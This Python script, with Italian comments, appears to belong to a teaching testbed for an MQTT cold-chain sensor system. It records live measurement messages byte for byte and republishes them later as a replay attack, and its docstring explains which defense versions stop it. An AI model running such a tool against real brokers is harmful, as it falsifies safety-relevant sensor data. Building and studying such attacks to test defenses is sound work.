"""Attacco replay, v0: registra misure vere e le ripubblica identiche più tardi.

    python attacks/replay.py
    python attacks/replay.py --node sim-01 --count 3 --delay 20
    python attacks/replay.py --count 5 --delay 5 --repeat 3

Variabili d'ambiente (le stesse del listener):
    MQTT_HOST  (default localhost)   MQTT_PORT  (default 1883)

A differenza dell'FDI, qui l'attaccante non inventa niente: non deve conoscere
il formato del payload, e nemmeno capirlo. Copia i byte esatti di messaggi veri
e li rimanda sullo stesso topic. Per questo funzionerà anche contro la v1:
la firma dice "questo messaggio l'ha scritto esp32-01", non "adesso".
Solo da v2 (ts + seq nel payload firmato) il gateway può accorgersene.

In v0 nel DB compaiono righe con lo stesso `p` e `received_at` diverso.
"""
from __future__ import annotations

import argparse
import logging
import os
import re
import sys
import threading
import time
from typing import Any

import paho.mqtt.client as mqtt

TOPIC_ALL = "coldchain/+/measure"
TOPIC_TEMPLATE = "coldchain/{node}/measure"
NODE_RE = re.compile(r"[a-z0-9-]{1,32}")
PUBLISH_TIMEOUT = 5  # secondi di attesa perché il messaggio lasci davvero il client

log = logging.getLogger("replay")


class Recorder:
    """Raccoglie i primi `count` messaggi; le callback girano nel thread di rete."""

    def __init__(self, topic: str, count: int) -> None:
        self.topic = topic
        self.count = count
        self.messages: list[tuple[str, bytes]] = []
        self.lock = threading.Lock()
        self.full = threading.Event()  # acceso quando abbiamo `count` messaggi


def show(payload: bytes) -> str:
    return payload.decode("utf-8", errors="replace")


def on_connect(client: mqtt.Client, rec: Recorder, flags: Any,
               reason_code: Any, properties: Any) -> None:
    if reason_code.is_failure:
        log.error("connessione rifiutata dal broker: %s", reason_code)
        return
    # Iscrizione qui e non dopo connect(): se paho si riconnette da solo,
    # l'iscrizione viene rifatta (una sessione nuova non la ricorda).
    if not rec.full.is_set():
        client.subscribe(rec.topic, qos=0)
        log.info("in ascolto su %s, registro %d messaggi...", rec.topic, rec.count)


def on_message(client: mqtt.Client, rec: Recorder, msg: mqtt.MQTTMessage) -> None:
    if msg.retain:
        return  # messaggio vecchio conservato dal broker, non una misura "in diretta"
    with rec.lock:
        if rec.full.is_set():
            return
        # bytes(...) copia: si conservano i byte esatti, senza decodificarli.
        rec.messages.append((msg.topic, bytes(msg.payload)))
        log.info("CAPTURED %d/%d %s %s", len(rec.messages), rec.count,
                 msg.topic, show(msg.payload))
        if len(rec.messages) >= rec.count:
            rec.full.set()


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="Attacco replay: registra e ripubblica misure (v0)")
    p.add_argument("--node", help="registra solo questo nodo (default: tutti)")
    p.add_argument("--count", type=int, default=5, help="messaggi da registrare (default 5)")
    p.add_argument("--timeout", type=float, default=60.0,
                   help="secondi massimi di registrazione (default 60)")
    p.add_argument("--delay", type=float, default=10.0,
                   help="secondi di attesa prima di ripubblicare (default 10)")
    p.add_argument("--repeat", type=int, default=1,
                   help="quante volte ripubblicare la registrazione (default 1)")
    p.add_argument("--interval", type=float, default=0.5,
                   help="secondi tra due messaggi ripubblicati (default 0.5)")
    args = p.parse_args()

    if args.node is not None and NODE_RE.fullmatch(args.node) is None:
        p.error("--node: solo [a-z0-9-], da 1 a 32 caratteri")
    if args.count < 1:
        p.error("--count deve essere almeno 1")
    if args.timeout <= 0:
        p.error("--timeout deve essere maggiore di 0")
    if args.delay < 0 or args.interval < 0:
        p.error("--delay e --interval non possono essere negativi")
    if args.repeat < 1:
        p.error("--repeat deve essere almeno 1")
    return args


def main() -> int:
    logging.basicConfig(level=logging.INFO,
                        format="%(asctime)s %(levelname)-7s %(message)s",
                        datefmt="%H:%M:%S")
    args = parse_args()

    host = os.environ.get("MQTT_HOST", "localhost")
    port = int(os.environ.get("MQTT_PORT", "1883"))
    topic = TOPIC_TEMPLATE.format(node=args.node) if args.node else TOPIC_ALL
    rec = Recorder(topic, args.count)

    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                         client_id=f"replay-{os.getpid()}")
    client.user_data_set(rec)
    client.on_connect = on_connect
    client.on_message = on_message
    try:
        client.connect(host, port, keepalive=30)
    except OSError as e:
        log.error("broker %s:%d non raggiungibile (%s): è avviato docker compose?", host, port, e)
        return 1

    client.loop_start()
    sent = total = 0
    try:
        # --- 1. registrazione ------------------------------------------------
        if not rec.full.wait(timeout=args.timeout):
            log.warning("timeout di %gs: registrati %d messaggi su %d",
                        args.timeout, len(rec.messages), args.count)
        # Da qui in poi non si registra più: senza questo, l'attaccante
        # riceverebbe anche i propri messaggi ripubblicati.
        client.unsubscribe(topic)
        with rec.lock:
            rec.full.set()
            recorded = list(rec.messages)
        if not recorded:
            log.error("nessun messaggio registrato: c'è un nodo (ESP32 o sim_node) che pubblica?")
            return 1

        # --- 2. attesa: i messaggi diventano "vecchi" -----------------------
        log.info("attendo %gs prima di ripubblicare...", args.delay)
        time.sleep(args.delay)

        # --- 3. ripubblicazione identica ------------------------------------
        total = len(recorded) * args.repeat
        for r in range(args.repeat):
            for i, (t, payload) in enumerate(recorded):
                info = client.publish(t, payload, qos=0, retain=False)
                # Con rc di errore wait_for_publish solleva RuntimeError: si controlla prima.
                if info.rc == mqtt.MQTT_ERR_SUCCESS:
                    info.wait_for_publish(timeout=PUBLISH_TIMEOUT)
                if info.rc == mqtt.MQTT_ERR_SUCCESS and info.is_published():
                    sent += 1
                    log.info("REPLAYED %s %s", t, show(payload))
                else:
                    log.warning("publish non riuscito (%s)", mqtt.error_string(info.rc))
                last = r == args.repeat - 1 and i == len(recorded) - 1
                if not last:
                    time.sleep(args.interval)
    except KeyboardInterrupt:
        log.info("interrotto dall'utente")
    finally:
        client.disconnect()
        client.loop_stop()
        if total:
            log.info("ripubblicati %d messaggi su %d", sent, total)
    return 0 if total and sent == total else 1


if __name__ == "__main__":
    sys.exit(main())
